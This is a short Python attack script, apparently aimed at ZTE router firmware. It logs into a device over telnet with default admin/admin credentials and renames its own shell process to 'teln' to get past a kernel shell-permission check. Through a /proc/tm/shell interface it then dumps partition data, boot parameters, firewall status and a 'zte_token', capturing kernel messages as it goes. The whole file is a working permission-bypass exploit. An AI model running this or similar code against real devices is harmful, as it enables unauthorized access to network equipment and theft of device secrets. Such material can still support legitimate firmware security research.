#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Thu bypass check_shell_permit: dat comm cua shell cha thanh 'teln'."""
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from tnclient import login  # noqa: E402


def run(t, cmd, total=180):
    t.send(cmd + "; echo __M''K__\n")
    return t.read_until([b'__MK__'], idle=0.8, total=total)


def txt(rb):
    s = rb.decode('latin1', 'replace')
    i = s.rfind('__MK__')
    return s[:i] if i >= 0 else s


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else '192.168.22.253'
    t = login(host, 'admin', 'admin', 23)
    try:
        steps = [
            "ps",
            "echo PID=$$ PPID=$PPID; cat /proc/$$/comm; cat /proc/$PPID/comm",
            "rm -f /tmp/kmsg; cat /proc/kmsg > /tmp/kmsg 2>&1 & KPID=$!; sleep 1; "
            "echo teln > /proc/$$/comm; echo NOWCOMM=$(cat /proc/$$/comm); "
            "sh -c \"echo 'jiffies' > /proc/tm/shell\"; "
            "sh -c \"echo '-a jiffies' > /proc/tm/shell\"; "
            "sh -c \"echo 'pt_info' > /proc/tm/shell\"; "
            "sh -c \"echo '-a pt_info' > /proc/tm/shell\"; "
            "sh -c \"echo 'ptPartition_info' > /proc/tm/shell\"; "
            "sh -c \"echo '-a ptPartition_info' > /proc/tm/shell\"; "
            "sh -c \"echo 'bootPara' > /proc/tm/shell\"; "
            "sh -c \"echo 'isOpenFW' > /proc/tm/shell\"; "
            "sh -c \"echo 'zte_token' > /proc/tm/shell\"; "
            "sleep 2; kill $KPID 2>/dev/null; echo ---KMSG---; cat /tmp/kmsg; "
            "echo sh > /proc/$$/comm",
        ]
        for c in steps:
            print(txt(run(t, c, 180)))
    finally:
        t.close()


if __name__ == '__main__':
    main()
